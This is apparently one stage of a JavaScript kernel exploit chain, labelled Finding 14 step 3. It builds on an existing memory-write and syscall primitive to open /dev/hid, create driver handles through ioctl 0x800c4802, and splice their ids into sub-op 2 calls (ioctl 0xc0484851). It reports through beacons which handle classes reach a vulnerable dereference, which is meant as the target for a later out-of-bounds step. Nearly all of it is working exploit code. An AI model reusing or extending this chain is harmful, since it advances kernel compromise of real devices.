// Finding 14 — step 3: does sub-op 2 RESOLVE an opened handle (reach the leaf)? idx=0.
//
// Step 2 (hid_f14open.js): ioctl 0x800c4802 opened a type-0 handle for all classes 0..23
// (ids 0x40700..0x1b0717). But an empty class slot still returns an id; only sub-op 2
// resolving to an endpoint proves the vulnerable deref (0x80cf0f30:60/123) is reachable.
//
// For each class C in 0..7 this: (1) opens a type-0 handle via 0x800c4802 and store_abs's
// the returned id into that class's sub-op-2 arg+4; (2) a write(/dev/null,_,1) returns 1
// and store_abs's it into every sub-op-2 arg+8 (count) AFTER the handle stores, so count
// is a valid 1 whether the chain's store_rax is 4- or 8-byte (an 8-byte handle store would
// otherwise clobber arg+8 to 0 -> EINVAL); (3) fires sub-op 2 (cmd 0xc0484851, byte0=2)
// with idx=0 (IN BOUNDS -> reads the legitimate ring cursor, no OOB). poc_main reads back
// the patched handle+count from each arg so a plumbing failure is distinguishable from a
// genuine kernel rejection.
//
// idx is 0 everywhere: this does NOT fire the OOB. It only decides reachability of the
// deref. Non-destructive (opens handles, writes 1 byte to /dev/null). Swap over payload.js,
// lint, reopen the User's Guide. Beacons: F14S / F14SUB.

const F14S_SYS_OPEN = 0x5;
const F14S_SYS_WRITE = 0x4;
const F14S_SYS_IOCTL = 0x36;
const F14S_HOPEN = 0x800c4802;
const F14S_SUBOP = 0xc0484851;
const F14S_NCLASS = 8; // classes 0..7 this run
const F14S_OUTSZ = 0x200;

function f14s_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let f14s = null;

function poc_run() {
  const backing = native_context.stage.backing;

  const mkpath = (nm) => {
    const p = malloc(nm.length + 1);
    for (let i = 0; i < nm.length; i++) write8(p + i, nm.charCodeAt(i));
    write8(p + nm.length, 0);
    return p;
  };

  const open_hid = f14s_syscall(F14S_SYS_OPEN, [mkpath('/dev/hid'), O_RDWR, 0]);
  open_hid.socket = true; // hid fd -> arg0 of every {fd:true} call
  const open_null = f14s_syscall(F14S_SYS_OPEN, [mkpath('/dev/null'), O_RDWR, 0]);

  const scr = malloc(8);
  write64(scr, 0);

  const sArg = [];
  const subcalls = [];
  const hopens = [];
  for (let c = 0; c < F14S_NCLASS; c++) {
    // sub-op-2 arg (built first so its address is known for store_abs targets)
    const sa = malloc(0x48);
    for (let i = 0; i < 0x48; i += 8) write64(sa + i, 0);
    write8(sa + 0x00, 2); // sub-opcode 2
    write32(sa + 0x04, 0); // handle  (patched from hopen rax)
    write32(sa + 0x08, 0); // count   (patched to 1 from write rax)
    write32(sa + 0x10, 0); // idx = 0 (in bounds; NO OOB)
    const out = malloc(F14S_OUTSZ);
    for (let i = 0; i < F14S_OUTSZ; i += 8) write64(out + i, 0);
    write64(sa + 0x40, out);
    sArg.push(sa);

    // handle-open for this class; store returned id into sa+4
    const ha = malloc(0x10);
    for (let i = 0; i < 0x10; i += 8) write64(ha + i, 0);
    write32(ha + 0x00, c); // class index
    write32(ha + 0x04, 0); // type 0
    write32(ha + 0x08, 0); // devid
    const hopen = f14s_syscall(F14S_SYS_IOCTL, [0, F14S_HOPEN, ha]);
    hopen.fd = true;
    hopen.store_abs = [sa + 0x04];
    hopens.push(hopen);

    const sub = f14s_syscall(F14S_SYS_IOCTL, [0, F14S_SUBOP, sa]);
    sub.fd = true;
    subcalls.push(sub);
  }

  // write(/dev/null, scr, 1) -> 1; store into every sub-op-2 arg+8 (count), AFTER the
  // handle stores and BEFORE the sub-op-2 calls, so count survives an 8-byte handle store.
  const wr = f14s_syscall(F14S_SYS_WRITE, [0, scr, 1]);
  open_null.forward = [{ to: wr, arg: 0 }]; // null fd -> write arg0
  wr.store_abs = sArg.map((sa) => sa + 0x08);

  const calls = [open_hid, open_null, ...hopens, wr, ...subcalls];

  f14s = {
    open_hid_slot: 1,
    // slots: 0 getpid,1 open_hid,2 open_null,3..3+N-1 hopens, 3+N wr, then subs
    sub_first_slot: 3 + F14S_NCLASS + 1,
    hopen_first_slot: 3,
    sArg_off: sArg.map((sa) => sa - backing),
  };
  return calls;
}

function poc_main() {
  if (!f14s) {
    beacon('F14S', 'state missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u32 = (off) => stage_view.getUint32(off, true) >>> 0;
  const fd = slot(f14s.open_hid_slot);
  beacon('F14S', `hid_open=${fd}`);
  flush_beacons();
  if (fd < 0) {
    beacon('F14S', 'VERDICT hid not open — stop');
    flush_beacons();
    return;
  }

  let resolved = [];
  for (let c = 0; c < F14S_NCLASS; c++) {
    const hret = slot(f14s.hopen_first_slot + c);
    const sret = slot(f14s.sub_first_slot + c);
    const patched_handle = u32(f14s.sArg_off[c] + 0x04);
    const patched_count = u32(f14s.sArg_off[c] + 0x08);
    const su = sret >>> 0;
    beacon(
      'F14SUB',
      `class=${c} hopen=0x${(hret >>> 0).toString(16)} ` +
        `arg.handle=0x${patched_handle.toString(16)} arg.count=${patched_count} ` +
        `subop2_ret=0x${su.toString(16)} (int=${sret})`,
    );
    // 0x803b00xx = hid error (not resolved / bad state); 0 or a small positive count =
    // reached the leaf (deref executed at idx 0). Flag the non-error results.
    if ((su & 0xffff0000) !== 0x803b0000) resolved.push(`c${c}:ret=0x${su.toString(16)}`);
    if ((c & 3) === 3) flush_beacons();
  }
  flush_beacons();
  beacon(
    'F14S',
    `VERDICT reached_leaf=[${resolved.join(' ')}] ` +
      `(non-0x803b error on a class => sub-op 2 resolved its handle & ran the deref; ` +
      `that class is the OOB target for step 4)`,
  );
  flush_beacons();
}
